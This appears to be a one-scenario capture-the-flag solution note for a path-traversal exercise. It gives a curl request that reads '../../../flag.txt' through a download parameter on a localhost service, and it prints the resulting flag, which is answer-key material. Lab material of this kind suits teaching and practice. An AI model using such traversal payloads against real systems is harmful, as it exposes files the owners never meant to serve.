# Scenario 084 — Path traversal

```
curl 'http://localhost:8084/download?file=../../../flag.txt'
```
Returns `FLAG{073aa0b879147a0ecc1b4a007316323b}`.
